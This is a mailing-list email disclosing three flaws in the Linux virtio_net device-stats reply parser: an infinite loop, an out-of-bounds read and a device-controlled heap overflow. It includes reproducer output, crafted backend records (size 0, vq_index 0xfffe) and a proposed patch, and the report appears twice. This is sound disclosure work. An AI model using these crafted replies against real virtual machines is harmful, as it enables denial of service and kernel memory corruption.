Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.208.53
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1798011653;
	b=LGacLBzMVuv352qO8CTSV5gqJcyFJ/WKPeq8877sEBMRYZYjzBxmKHqzil1ynd9w9b7f
	 bgfex+HG4vJ8IFhvZmrf4MOMv+hAgQFkE5mwIOmSRX8I5PVTstl9/qZ2d3JcTmtgrwbsB
	 qH40X7y7anZ7QqaKMTIKhkj+itX+oM8gmu/IeKp+y3n9BjYIj3gYI0mQVw7rCMTvtDCFk
	 t9IpnY4h/8fUylmgGR9XYG/mhpY/8biEYmFHmLHSO9zJ2DuEON29tpQnsf1CBMtk+oUAR
	 Q0x7U8mmQq2cakV/c4DgtEvcE6VWAsVKCnGNrPZRNDD2hSv/CxOGOM24sZ0WI3Sc8FQ==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798011653;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:
	 MIME-Version:References:In-Reply-To:From:Date:X-Gm-Features:
	 Message-ID:Subject:To:Cc:Content-Type;
	bh=puaPNiCRYLxXwoa2jrBjakquPj6sNSMDGOERehpmdrw=;
	b=tbtk0WbYyyiypvIdcwyshNIBEZdQXx2H83k7f9ixx5698VS3sO6/ToSyZmM2UVqrIYP+
	 RU9hHt/fMFTX/mM5tIcsMpodRqoxGDSkcEqKV852tL59rms8AS5IkvQYZD/vLxmkXd2yx
	 FvY4d/VgTNXUhDsyM0q7EQJfjwd9EIZ9EMfSrBfvdx23dFj0LI7wSxSPp9eDKQu4xobe2
	 PlrPDUNuhw6pFGDukCTg65ILQCUtH1hHX9a8etnUBm5eGRB3oFEOvzxkw9hNima4lTEzA
	 14NLO96LtDQMjrAmABF9z2y1is/958qzuoG0PtB/RXLk8p85q0X12xa3PhkG9K9hltQ==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=gmail.com;
	spf=pass smtp.mailfrom=gmail.com;
	dkim=pass header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=jItAUGOi;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.208.53
Received: from mail-ed1-f53.google.com (mail-ed1-f53.google.com [209.85.208.53])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 5CFE9606A333
	for <netdev@vger.kernel.org>; Wed, 23 Dec 2026 07:40:52 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 5CFE9606A333
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=gmail.com
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=gmail.com
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=jItAUGOi
Received: by mail-ed1-f53.google.com with SMTP id 4fb4d7f45d1cf-6b7ddb99db4so1953882a12.0
        for <netdev@vger.kernel.org>; Tue, 22 Dec 2026 23:40:52 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1798011651; cv=none;
        d=google.com; s=arc-20260327;
        b=PRW3NSriWzPOqOPjbMOvZlZ33seaQg1rubkhYRIB05GiZJRlTvX5N1h0n40tEg44ol
         6P4gteGnKNqL2YcKr+bKxi3E5Z8JzdUFeRMCCG6SLDH1CuQ/tctZxz1GyH8fSjJLTARw
         EsSqmQGj0cOJevh83cIdoBxDwXdGKnxXHHviyh3RfrmjCzqr7k5hpy8mzUdrwp2Y4Vs9
         5e46K0iKEI87ewwZ5ID5mwnp9lHEgDn1UyIU/TE8CCz6b4YZTHU4Bag2ZVfkzM2y/DWb
         Qi6Kb3WUhQUs2jvE0mR4Gv8G7zARlPIbxyNzV2BUHXArwAmsMuhPw8k9tauEqebqNgIZ
         u0aw==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=cc:to:subject:message-id:date:from:in-reply-to:references
         :mime-version:dkim-signature;
        bh=puaPNiCRYLxXwoa2jrBjakquPj6sNSMDGOERehpmdrw=;
        fh=oVexL7+sMF3sJciETqBEgD1Aku8iKDiisUU/YIWPEhs=;
        b=tDWB7VF/ck3HmCiVRNvszuLLFDo3lmgSSOABdvdmkIu4w54IARFu5B3o3KSlNg/59A
         3CtZQgYXNWqyddUBmTmxPBKTR0LhLwykAPTwhnDSy6xONz9jB9F50YWIGbkzs7NWt3Et
         xYn0ir5hs8OvR4/drchrnoUk+ouz0blzC0Hexa0t0McmlcmzzJaLc9RH1RSdvcnlIs+F
         ePpj56iUJ7gh8q5Q4Oq5kT8lkqoY9py4EBGq37pGUYjYkoykgFbQHETlkBfZIlQjGlHZ
         wkNY+fvRq7XXr/48nQouY1S+8oHB/ppHSUVt5RpD2J6wNsgSDqDvDFyzdvmXxEZIbA/D
         Z9NQ==;
        darn=vger.kernel.org
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=gmail.com; s=20260707; t=1798011651; x=1798616451; darn=vger.kernel.org;
        h=content-type:cc:to:subject:message-id:date:from:in-reply-to
         :references:mime-version:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=puaPNiCRYLxXwoa2jrBjakquPj6sNSMDGOERehpmdrw=;
        b=jItAUGOi4UYfnYeCPEjfZbYNmgr90mKG00xIvE7TawllV3p2fcvgdgFXZuq4Vr7xn+
         B0hiFauS/bFYm+kR/54Nvzt6LB8MSyKy8h+wPDYiEse8pcBRlrs7YXQBIM5VooypcLJ+
         YezwM2zvOzcloy0pJZLRAvlYKiZWdqm7s6AIKmx/xxcTLQgCPvdAc9bndsjougYoR//j
         nugrFZ6uajE7eSSq5A25f1GcrpXojan6KkOlUo/JYHJ/FguzndfvsuXV1kX3QxU/kZ82
         /OCgyXcqmdMVEcA4PcSN8YVZGIW6mNIRi897iVX3GiyDcF47kmt3EX+1lkLHTQHunQ+C
         ylzw==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798011651; x=1798616451;
        h=content-type:cc:to:subject:message-id:date:from:in-reply-to
         :references:mime-version:x-gm-gg:x-gm-message-state:from:to:cc
         :subject:date:message-id:reply-to:content-type;
        bh=puaPNiCRYLxXwoa2jrBjakquPj6sNSMDGOERehpmdrw=;
        b=H7PVZiiSIjj+CGMaCe0P6CaBlEOZLjjDlxwUYywD3xSdIPvA2i+nIwAqgNGa5pkmCb
         YQoUeK5rB1z5aOI4NNOVUI3kmWTWRPXM837e+GmBvovksIhENQbAOCNctii5bJXBCRs0
         Bo4togrqaPVq+rNQFxRJjNqLycKjtNd7tdEmKLM6AsGSP0uBrXyj0jlU0+2jW3ir3t/f
         wUJf1hUxeTqQgNulhoSWUH1D7P52Fn9C0Hzx5XBgxXfk09B8TWqlpCsxAY8c+L8IWLoi
         dWdCGrB7WLPw1ZXJcKQGJ900E3ezAv4bpVUqdq44TB33mlimyGuyI9AomzxJgHTJheRr
         NnsQ==
X-Forwarded-Encrypted: i=1; AL+hErGRHP7YpdSkvDg6vq5tQD0lUBYC3a0YuyYxQtaofY08MKNi+GBvjZh41SKKH51iqvJw/5zdJTs=@vger.kernel.org
X-Gm-Message-State: AB4q+uGCy9hNo+98aKRoSTt1FV6xdyDuyStyP2a9QAo+nE4KCuSVyMcY
	syXWwML8aprlDfC6ASVHjpLWvWeLDHjeiW+6JP2/rsPOMrdS3WIWx7/bR/dKouDV6JDJ0e7iUmG
	KGmEOQrD2bqTz41IrSJELi2vrftcD+gc9PAYjDXywbWGm
X-Gm-Gg: AZFdTZfroGtaUiTQXj8JsmsoYUNHnwUyUYXWkP8w12KIAr3CLYS8W/HvMjlnGzWsa/X
	H6uwPG3SGdJaslXGWLnmxP81BzT8028aQu57JZFIaI/Tm/fkEZ8OeEFEmwjw+NNlSS9+ghR0jiC
	JF9nLsmUzX2yE50A9+DAM1WWzo5bgqqWJYPOrKo8ciz4rt9I5OH1VuhENz7R5tlvLvy5saKVsFf
	9oLyIJVtM4q7tsLpkBxQvodgyfuvfigQiMfW4mGdnD0yXlw+CAZAD8kYrw3Qa0jgtodZcG5CHTF
	ReXVt5aJieISPtMsHnLCrg7bn6qDbKJBguEi5+oJ7ZzQqe292N99jC1nwZR00LIB2xKxGqYtDnL
	PPLfqDz/OKESwijZ/5EL/i2NK5JFuIAsaUsj2GiEgoj+M/6gV9hpv36Osr0pq
X-Received: by 2002:a05:6402:13d5:b0:6d2:8b03:9c57 with SMTP id
 4fb4d7f45d1cf-6d2ff3003c0mr2898925a12.22.1798011650192; Tue, 22 Dec 2026
 23:40:50 -0800 (PST)
X-Mailing-List: netdev@vger.kernel.org
List-Id: <netdev.vger.kernel.org>
List-Post: <mailto:netdev@vger.kernel.org>
List-Help: <mailto:netdev+help@vger.kernel.org>
List-Subscribe: <mailto:netdev+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:netdev+unsubscribe@vger.kernel.org>
List-Owner: <mailto:netdev+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
References: <CAOzJNUROL0BrCo0rAeizPSF8RCYjxtgQOyjbngrAJwzkfS+NZA@mail.gmail.com>
In-Reply-To: <CAOzJNUROL0BrCo0rAeizPSF8RCYjxtgQOyjbngrAJwzkfS+NZA@mail.gmail.com>
From: Anh Quynh <quynhanhhh75@gmail.com>
Date: Wed, 23 Dec 2026 14:40:36 +0700
X-Gm-Features: Aa3M54qju5RiX7czr_9wneCHmGw-NaT6erasxDSjkqL4KNxpEaTnQSpOAMy7wGE
Message-ID: <CAOzJNURS++DCK6k5SgysJdvF4mkrQ7r_P05x=usN5VDoz0x6iQ@mail.gmail.com>
Subject: [Bug Report] virtio_net: unvalidated device-stats reply -> OOB write
 (device-controlled offset and value, up to ~3 MB) and infinite-loop DoS (VIRTIO_NET_F_DEVICE_STATS)
To: security@kernel.org
Cc: mst@redhat.com, jasowang@redhat.com, xuanzhuo@linux.alibaba.com, 
	netdev@vger.kernel.org
Content-Type: multipart/mixed; boundary="000000000000b68c980663483555"

--000000000000b68c980663483555
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

  Apologies for missing the subject line in my previous email. Please
find the complete report and proposed patches attached below.

  Reporter: Quynh Anh quynhanhhh75@gmail.com

## 1. Summary

`__virtnet_get_hw_stats()` (drivers/net/virtio_net.c:4996-5024) parses
the reply of the
`VIRTIO_NET_CTRL_STATS_GET` control command. Every byte of that reply
is written by the
virtio backend (QEMU, a vhost-user application such as DPDK, a VDUSE
userspace daemon),
i.e. by an untrusted component, but the parse loop trusts it completely:

```c
for (p =3D reply; p - reply < res_size; p +=3D le16_to_cpu(hdr->size)) {
/* :5017 */
        hdr =3D p;
        qid =3D le16_to_cpu(hdr->vq_index);
/* :5019 */
        virtnet_fill_stats(vi, qid, ctx, p, false, hdr->type);
/* :5020 */
}
```

Three things are not validated:

* **Issue 1 (infinite loop / DoS):** `hdr->size` is the loop stride. A
record with
  `size =3D=3D 0` never advances `p` -> the CPU spins in the loop forever.
Triggerable by an
  unprivileged guest user with `ethtool -S` (no capability required);
no lock is held, so
  the impact is a soft lockup of one CPU per call.
* **Issue 2 (OOB read):** the loop condition allows `p` to stop at any byte=
 in
  `[reply, reply + res_size)`; `hdr =3D p` then reads 8 header bytes, so
the tail of the
  reply buffer can be read past the end (up to 7 bytes past a
`kmalloc(res_size)` object,
  `res_size` computed at :5068-5086).
* **Issue 3 (OOB write, the severe one):** `hdr->vq_index` is not whitelist=
ed.
  `vq_type()` (:657-666) maps every even qid to an RX queue and every
odd qid to a TX
  queue with no bound by `curr_queue_pairs`, and
`virtnet_fill_stats()` uses `qid / 2`
  as the queue slot:

  ```c
  offset +=3D num_cq + num_rx * vi->curr_queue_pairs + num_tx * (qid /
2);   /* :4894 (TX) */
  offset +=3D num_cq + num_rx * (qid / 2);
    /* :4905 (RX) */
  ...
  ctx->data[offset + i] =3D le64_to_cpu(*v);
    /* :4984 */
  ```

  The output buffer (`ctx->data`) is the ethtool stats array sized
from the *requested*
  statistics (:5130-5147), so a backend record with a large `vq_index`
makes the kernel
  write 64-bit values **read back from the reply** far past the end of
that buffer.
  Both the write offset (up to `qid =3D 0xffff`) and the written value are =
fully
  device-controlled.

All three are triggered by an **unprivileged user inside the guest**
(`ethtool -S`,
ETHTOOL_GSTATS; the qstats netlink callbacks `virtnet_get_queue_stats_rx/tx=
`
:5693/:5706 reach the same parse loop), provided the device negotiated
`VIRTIO_NET_F_DEVICE_STATS` (feature bit offered by the backend the
attacker's side).

## 2. Affected versions

All kernels with `VIRTIO_NET_F_DEVICE_STATS` driver support (device
statistics feature,
added in v6.10) up to current master. Verified on commit
`c912c0c963de8cfd561de2f7711a06eb3a623f6c` (master, 2026-12-21,
7.4-rc). Independent of
host features; the bug lives entirely in the driver's reply handling.

## 3. Impact

### Attack vector and scope

For the CVE record, this should be described as improper validation of a
device-controlled reply leading to an out-of-bounds write and a denial
of service

* The attacker is the **virtio backend**, not a network peer. No
packet reaches this code
  path over the network; an off-host attacker must compromise the
backend process first.
  The correct framing is "malicious or compromised device/backend
attacks the guest
  kernel" the established virtio threat model. The same driver already
validates other
  device-supplied data on that basis (rx buffer length, `num_buffers`
checks in the
  receive path).
* Issue 3 is a controlled **kernel heap OOB write**: forward-only
offset (base + up to
  ~3.0 MB), 64-bit value fully controlled, repeatable per reply
record, landing offset
  selectable at 8-byte granularity within the window via the
`vq_index`/type combination.
  That is an EoP/LPE-class primitive inside the guest kernel; no
exploit chain is shown
  here no heap grooming, KASLR or CFI bypass is claimed.
* Guaranteed today: reliable guest-kernel DoS from an unprivileged guest us=
er
  (infinite-loop soft lockup; wild-write crash ~3 MB past the object).

Suggested (self-assessed) CVSS 3.1 base vector for the guest-kernel LPE fra=
ming:
`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` =3D **7.8 High** (the
standard mapping for
this vector class; final scoring belongs to the kernel CNA).

### Measured bounds

Computed from the exact driver formulas; all-classes configuration,
`curr_queue_pairs =3D 2`, `max_queue_pairs =3D 2`:

| quantity | value |
|---|---|
| ethtool output buffer (victim) | 71 u64 =3D **568 bytes** |
| reply buffer `res_size` (device fills) | **328 bytes** |
| first OOB write, TX record `qid =3D 0xffff` | byte 2,883,920 ->
**+2,883,352 bytes** past the buffer |
| first OOB write, RX record `qid =3D 0xfffe` (max reach) | byte
3,145,880 -> **+3,145,312 bytes (~3.0 MB)** past the buffer |
| minimal config (only RX_BASIC+TX_BASIC) | still **+2.5 MB** past a
432-byte buffer |

## 4. Reproducer

The reproducer runs the exact parse logic of commit
`c912c0c963de8cfd561de2f7711a06eb3a623f6c`
in userspace; every mirrored function is labeled with its source line
(`vq_type()`,
`virtnet_stats_ctx_init()`, `virtnet_fill_stats()`, the unmodified
parse loop). The backend
is simulated: `reply` is a fully attacker-controlled buffer of exactly
`res_size` bytes, the
victim buffer is sized exactly like the ethtool stats array. Built
with ASan it corresponds
to what KASAN reports in a guest (`slab-out-of-bounds WRITE`).

`bash run.sh` build + five cases (full log in `poc-output.txt`):

**Case 0 (sanity):** a well-formed reply parses correctly, all writes in bo=
unds:

```
[PASS] benign reply parsed, values round-trip (rx_packets q0 =3D 100),
all writes in bounds
```

**Case 1 (Issue 1):** one record with `size =3D=3D 0`:

```
[*] device reply: ONE record, size =3D=3D 0, vq_index=3D0, type=3DRX_BASIC
[!] STILL INSIDE THE PARSE LOOP after 2s: 45,913,385 iterations, p
never advanced (record size =3D=3D 0)
RESULT: infinite loop reproduced (exit 42 =3D killed while spinning)
```

**Case 2 (Issue 3, tuned offset):** record `vq_index=3D0x0005` (odd ->
TX), `type=3DTX_BASIC`:

```
[*] fill_stats offset =3D 75 (u64 index) =3D byte 600
[*] buffer is 568 bytes -> first write is +32 bytes past the end,
value =3D 0x4141414141414141
=3D=3D2077=3D=3DERROR: AddressSanitizer: heap-buffer-overflow on address
0x5160000002d8 ...
    WRITE of size 8 ...
0x5160000002d8 is located 32 bytes after 568-byte region
[0x516000000080,0x5160000002b8)
```

**Case 3 (Issue 3, max reach):** record `vq_index=3D0xfffe` (even -> RX):

```
[*] fill_stats offset =3D 393235 (u64 index) =3D byte 3145880
[*] buffer is 568 bytes -> first write is +3145312 bytes past the end,
value =3D 0x4141414141414141
=3D=3D2081=3D=3DERROR: AddressSanitizer: SEGV on unknown address 0x51600030=
0118 ...
    The signal is caused by a WRITE memory access.
```

**Case 4 (fix validation):** the same three attack replies against the
patched parse loop
(`__virtnet_get_hw_stats_fixed()` in the reproducer is exactly what
`virtio-net-device-stats-oob-write.patch` produces):

```
[PASS] patched parser: benign reply still parsed (rx_packets q0 =3D 100)
[PASS] patched parser: size=3D=3D0 record rejected, loop terminated (no spi=
n)
[PASS] patched parser: vq_index=3D5 record rejected, all 71 output
entries untouched
```

### Kernel-side reproduction

1. Host: expose a virtio-net device with `VIRTIO_NET_F_DEVICE_STATS`
from a backend that
   can reply arbitrarily - VDUSE (userspace daemon) is the simplest; a patc=
hed
   qemu/vhost-user backend behaves the same.
2. Guest: kernel with `CONFIG_KASAN=3Dy`, any unprivileged user runs
`ethtool -S eth0`.
3. Backend returns a single record `{type=3DRX_BASIC, vq_index=3D0,
size=3D0}` -> CPU spins in
   the parse loop (soft lockup watchdog fires; no lock held).
4. Backend returns `{type=3DTX_BASIC, vq_index=3D<tuned>, size=3D40,
values=3D0x41...}` -> KASAN:
   `slab-out-of-bounds WRITE of size 8` in `virtnet_fill_stats`
(virtio_net.c:4984).

## 5. Proposed fix (attached: `virtio-net-device-stats-oob-write.patch`)

Two-patch series, minimal and backport-friendly:

1. **virtio_net: validate device-stats reply record stride** before
using a record,
   require the header to fit in the reply buffer, `size >=3D sizeof(*hdr)` =
and
   `p - reply + size <=3D res_size`; otherwise end the parse (statistics
are simply
   incomplete same treatment as other short replies). Fixes Issue 1 and Iss=
ue 2.
2. **virtio_net: whitelist the vq index in device-stats reply
records** accept only
   `qid < 2 * curr_queue_pairs` (plus `qid =3D=3D 2 * max_queue_pairs`
when control-queue
   statistics were requested); anything else ends the parse. Fixes Issue 3.

Both patches apply cleanly to commit `c912c0c963de8cfd561de2f7711a06eb3a623=
f6c`
(`git am` verified on the pristine file).
Case 4 above runs the patched logic against all three attacks: benign
parsing unchanged,
both attacks rejected.

Note: please add the `Fixes:` tag pointing at the commit that introduced
`__virtnet_get_hw_stats()` (device-stats support, v6.10). I did not
want to guess a
commit id.


V=C3=A0o Th=E1=BB=A9 4, 23 thg 12, 2026 va=CC=80o lu=CC=81c 14:38 Anh Quynh
<quynhanhhh75@gmail.com> =C4=91=C3=A3 vi=E1=BA=BFt:
>
>
> Reporter: Quynh Anh quynhanhhh75@gmail.com
>
> ## 1. Summary
>
> `__virtnet_get_hw_stats()` (drivers/net/virtio_net.c:4996-5024) parses th=
e reply of the
> `VIRTIO_NET_CTRL_STATS_GET` control command. Every byte of that reply is =
written by the
> virtio backend (QEMU, a vhost-user application such as DPDK, a VDUSE user=
space daemon),
> i.e. by an untrusted component, but the parse loop trusts it completely:
>
> ```c
> for (p =3D reply; p - reply < res_size; p +=3D le16_to_cpu(hdr->size)) { =
  /* :5017 */
>         hdr =3D p;
>         qid =3D le16_to_cpu(hdr->vq_index);                             /=
* :5019 */
>         virtnet_fill_stats(vi, qid, ctx, p, false, hdr->type);        /* =
:5020 */
> }
> ```
>
> Three things are not validated:
>
> * **Issue 1 (infinite loop / DoS):** `hdr->size` is the loop stride. A re=
cord with
>   `size =3D=3D 0` never advances `p` -> the CPU spins in the loop forever=
. Triggerable by an
>   unprivileged guest user with `ethtool -S` (no capability required); no =
lock is held, so
>   the impact is a soft lockup of one CPU per call.
> * **Issue 2 (OOB read):** the loop condition allows `p` to stop at any by=
te in
>   `[reply, reply + res_size)`; `hdr =3D p` then reads 8 header bytes, so =
the tail of the
>   reply buffer can be read past the end (up to 7 bytes past a `kmalloc(re=
s_size)` object,
>   `res_size` computed at :5068-5086).
> * **Issue 3 (OOB write, the severe one):** `hdr->vq_index` is not whiteli=
sted.
>   `vq_type()` (:657-666) maps every even qid to an RX queue and every odd=
 qid to a TX
>   queue with no bound by `curr_queue_pairs`, and `virtnet_fill_stats()` u=
ses `qid / 2`
>   as the queue slot:
>
>   ```c
>   offset +=3D num_cq + num_rx * vi->curr_queue_pairs + num_tx * (qid / 2)=
;   /* :4894 (TX) */
>   offset +=3D num_cq + num_rx * (qid / 2);                               =
    /* :4905 (RX) */
>   ...
>   ctx->data[offset + i] =3D le64_to_cpu(*v);                             =
    /* :4984 */
>   ```
>
>   The output buffer (`ctx->data`) is the ethtool stats array sized from t=
he *requested*
>   statistics (:5130-5147), so a backend record with a large `vq_index` ma=
kes the kernel
>   write 64-bit values **read back from the reply** far past the end of th=
at buffer.
>   Both the write offset (up to `qid =3D 0xffff`) and the written value ar=
e fully
>   device-controlled.
>
> All three are triggered by an **unprivileged user inside the guest** (`et=
htool -S`,
> ETHTOOL_GSTATS; the qstats netlink callbacks `virtnet_get_queue_stats_rx/=
tx`
> :5693/:5706 reach the same parse loop), provided the device negotiated
> `VIRTIO_NET_F_DEVICE_STATS` (feature bit offered by the backend the attac=
ker's side).
>
> ## 2. Affected versions
>
> All kernels with `VIRTIO_NET_F_DEVICE_STATS` driver support (device stati=
stics feature,
> added in v6.10) up to current master. Verified on commit
> `c912c0c963de8cfd561de2f7711a06eb3a623f6c` (master, 2026-12-21, 7.4-rc). =
Independent of
> host features; the bug lives entirely in the driver's reply handling.
>
> ## 3. Impact
>
> ### Attack vector and scope
>
> For the CVE record, this should be described as improper validation of a
> device-controlled reply leading to an out-of-bounds write and a denial of=
 service
>
> * The attacker is the **virtio backend**, not a network peer. No packet r=
eaches this code
>   path over the network; an off-host attacker must compromise the backend=
 process first.
>   The correct framing is "malicious or compromised device/backend attacks=
 the guest
>   kernel" the established virtio threat model. The same driver already va=
lidates other
>   device-supplied data on that basis (rx buffer length, `num_buffers` che=
cks in the
>   receive path).
> * Issue 3 is a controlled **kernel heap OOB write**: forward-only offset =
(base + up to
>   ~3.0 MB), 64-bit value fully controlled, repeatable per reply record, l=
anding offset
>   selectable at 8-byte granularity within the window via the `vq_index`/t=
ype combination.
>   That is an EoP/LPE-class primitive inside the guest kernel; no exploit =
chain is shown
>   here no heap grooming, KASLR or CFI bypass is claimed.
> * Guaranteed today: reliable guest-kernel DoS from an unprivileged guest =
user
>   (infinite-loop soft lockup; wild-write crash ~3 MB past the object).
>
> Suggested (self-assessed) CVSS 3.1 base vector for the guest-kernel LPE f=
raming:
> `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` =3D **7.8 High** (the stan=
dard mapping for
> this vector class; final scoring belongs to the kernel CNA).
>
> ### Measured bounds
>
> Computed from the exact driver formulas; all-classes configuration,
> `curr_queue_pairs =3D 2`, `max_queue_pairs =3D 2`:
>
> | quantity | value |
> |---|---|
> | ethtool output buffer (victim) | 71 u64 =3D **568 bytes** |
> | reply buffer `res_size` (device fills) | **328 bytes** |
> | first OOB write, TX record `qid =3D 0xffff` | byte 2,883,920 -> **+2,88=
3,352 bytes** past the buffer |
> | first OOB write, RX record `qid =3D 0xfffe` (max reach) | byte 3,145,88=
0 -> **+3,145,312 bytes (~3.0 MB)** past the buffer |
> | minimal config (only RX_BASIC+TX_BASIC) | still **+2.5 MB** past a 432-=
byte buffer |
>
> ## 4. Reproducer
>
> The reproducer runs the exact parse logic of commit `c912c0c963de8cfd561d=
e2f7711a06eb3a623f6c`
> in userspace; every mirrored function is labeled with its source line (`v=
q_type()`,
> `virtnet_stats_ctx_init()`, `virtnet_fill_stats()`, the unmodified parse =
loop). The backend
> is simulated: `reply` is a fully attacker-controlled buffer of exactly `r=
es_size` bytes, the
> victim buffer is sized exactly like the ethtool stats array. Built with A=
San it corresponds
> to what KASAN reports in a guest (`slab-out-of-bounds WRITE`).
>
> `bash run.sh` build + five cases (full log in `poc-output.txt`):
>
> **Case 0 (sanity):** a well-formed reply parses correctly, all writes in =
bounds:
>
> ```
> [PASS] benign reply parsed, values round-trip (rx_packets q0 =3D 100), al=
l writes in bounds
> ```
>
> **Case 1 (Issue 1):** one record with `size =3D=3D 0`:
>
> ```
> [*] device reply: ONE record, size =3D=3D 0, vq_index=3D0, type=3DRX_BASI=
C
> [!] STILL INSIDE THE PARSE LOOP after 2s: 45,913,385 iterations, p never =
advanced (record size =3D=3D 0)
> RESULT: infinite loop reproduced (exit 42 =3D killed while spinning)
> ```
>
> **Case 2 (Issue 3, tuned offset):** record `vq_index=3D0x0005` (odd -> TX=
), `type=3DTX_BASIC`:
>
> ```
> [*] fill_stats offset =3D 75 (u64 index) =3D byte 600
> [*] buffer is 568 bytes -> first write is +32 bytes past the end, value =
=3D 0x4141414141414141
> =3D=3D2077=3D=3DERROR: AddressSanitizer: heap-buffer-overflow on address =
0x5160000002d8 ...
>     WRITE of size 8 ...
> 0x5160000002d8 is located 32 bytes after 568-byte region [0x516000000080,=
0x5160000002b8)
> ```
>
> **Case 3 (Issue 3, max reach):** record `vq_index=3D0xfffe` (even -> RX):
>
> ```
> [*] fill_stats offset =3D 393235 (u64 index) =3D byte 3145880
> [*] buffer is 568 bytes -> first write is +3145312 bytes past the end, va=
lue =3D 0x4141414141414141
> =3D=3D2081=3D=3DERROR: AddressSanitizer: SEGV on unknown address 0x516000=
300118 ...
>     The signal is caused by a WRITE memory access.
> ```
>
> **Case 4 (fix validation):** the same three attack replies against the pa=
tched parse loop
> (`__virtnet_get_hw_stats_fixed()` in the reproducer is exactly what
> `virtio-net-device-stats-oob-write.patch` produces):
>
> ```
> [PASS] patched parser: benign reply still parsed (rx_packets q0 =3D 100)
> [PASS] patched parser: size=3D=3D0 record rejected, loop terminated (no s=
pin)
> [PASS] patched parser: vq_index=3D5 record rejected, all 71 output entrie=
s untouched
> ```
>
> ### Kernel-side reproduction
>
> 1. Host: expose a virtio-net device with `VIRTIO_NET_F_DEVICE_STATS` from=
 a backend that
>    can reply arbitrarily - VDUSE (userspace daemon) is the simplest; a pa=
tched
>    qemu/vhost-user backend behaves the same.
> 2. Guest: kernel with `CONFIG_KASAN=3Dy`, any unprivileged user runs `eth=
tool -S eth0`.
> 3. Backend returns a single record `{type=3DRX_BASIC, vq_index=3D0, size=
=3D0}` -> CPU spins in
>    the parse loop (soft lockup watchdog fires; no lock held).
> 4. Backend returns `{type=3DTX_BASIC, vq_index=3D<tuned>, size=3D40, valu=
es=3D0x41...}` -> KASAN:
>    `slab-out-of-bounds WRITE of size 8` in `virtnet_fill_stats` (virtio_n=
et.c:4984).
>
> ## 5. Proposed fix (attached: `virtio-net-device-stats-oob-write.patch`)
>
> Two-patch series, minimal and backport-friendly:
>
> 1. **virtio_net: validate device-stats reply record stride** before using=
 a record,
>    require the header to fit in the reply buffer, `size >=3D sizeof(*hdr)=
` and
>    `p - reply + size <=3D res_size`; otherwise end the parse (statistics =
are simply
>    incomplete same treatment as other short replies). Fixes Issue 1 and I=
ssue 2.
> 2. **virtio_net: whitelist the vq index in device-stats reply records** a=
ccept only
>    `qid < 2 * curr_queue_pairs` (plus `qid =3D=3D 2 * max_queue_pairs` wh=
en control-queue
>    statistics were requested); anything else ends the parse. Fixes Issue =
3.
>
> Both patches apply cleanly to commit `c912c0c963de8cfd561de2f7711a06eb3a6=
23f6c`
> (`git am` verified on the pristine file).
> Case 4 above runs the patched logic against all three attacks: benign par=
sing unchanged,
> both attacks rejected.
>
> Note: please add the `Fixes:` tag pointing at the commit that introduced
> `__virtnet_get_hw_stats()` (device-stats support, v6.10). I did not want =
to guess a
> commit id.

--000000000000b68c980663483555
Content-Type: text/plain; charset="US-ASCII"; name="poc-output.txt"
Content-Disposition: attachment; filename="poc-output.txt"
Content-Transfer-Encoding: base64
Content-ID: <f_mxztpbed4>
X-Attachment-Id: f_mxztpbed4

WzIwMjYtMTItMjMgMDc6MjI6NDAgVVRDXSBob3N0OiA1LjEwLjEzNC0wMTMuMTUua2FuZ2Fyb28u
YWw4Lng4Nl82NCBnY2MgKERlYmlhbiAxNC4yLjAtMTkpIDE0LjIuMAoKLS0tLS0tLS0tLS0tLS0t
LS0gQlVJTEQgKGdjYyAtZnNhbml0aXplPWFkZHJlc3MgLWcgLU8wKSAtLS0tLS0tLS0tLS0tLS0t
LQpidWlsZCBPSzogNjU3MjggYnl0ZXMKCi0tLS0tLS0tLS0tLS0tLS0tIENBU0UgMCAoc2FuaXR5
KTogd2VsbC1mb3JtZWQgZGV2aWNlIHJlcGx5IC0+IHBhcnNlcywgYWxsIHdyaXRlcyBpbiBib3Vu
ZHMgLS0tLS0tLS0tLS0tLS0tLS0KWypdIGRyaXZlciBjb25maWc6IGN1cnJfcXVldWVfcGFpcnM9
MiBtYXhfcXVldWVfcGFpcnM9MiBjYXA9MHg3ZgpbKl0gZGVzY19udW06IG51bV9yeD0xMiBudW1f
dHg9MTEgbnVtX2NxPTIKWypdIHZpY3RpbSBvdXRwdXQgYnVmZmVyIChldGh0b29sKTogNzEgdTY0
